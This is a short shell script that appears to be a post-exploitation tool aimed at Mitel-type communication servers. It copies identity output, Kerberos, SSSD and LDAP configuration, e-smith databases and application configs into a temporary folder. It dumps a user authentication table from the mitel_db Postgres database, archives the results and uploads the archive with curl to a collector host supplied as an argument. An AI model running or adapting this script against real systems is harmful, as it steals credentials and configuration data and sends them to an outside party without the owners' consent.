#!/bin/sh
label=$1
collector=$2
mkdir -p /tmp/rc
id > /tmp/rc/recon.txt
cat /etc/os-release /etc/krb5.conf /etc/sssd/sssd.conf >> /tmp/rc/recon.txt
cat /etc/masldap/* >> /tmp/rc/recon.txt
cat /home/e-smith/db/* >> /tmp/rc/recon.txt
cat /home/e-smith/mas/* /usr/awc/conf/* >> /tmp/rc/recon.txt
su - awc -c "psql -d mitel_db -c 'SELECT * FROM sdsccschema.gdm_user_authentication'" > /tmp/rc/auth.txt
tar -czf /tmp/ru_bundle.tgz /tmp/rc
curl --data-binary @/tmp/ru_bundle.tgz "$collector/$label"
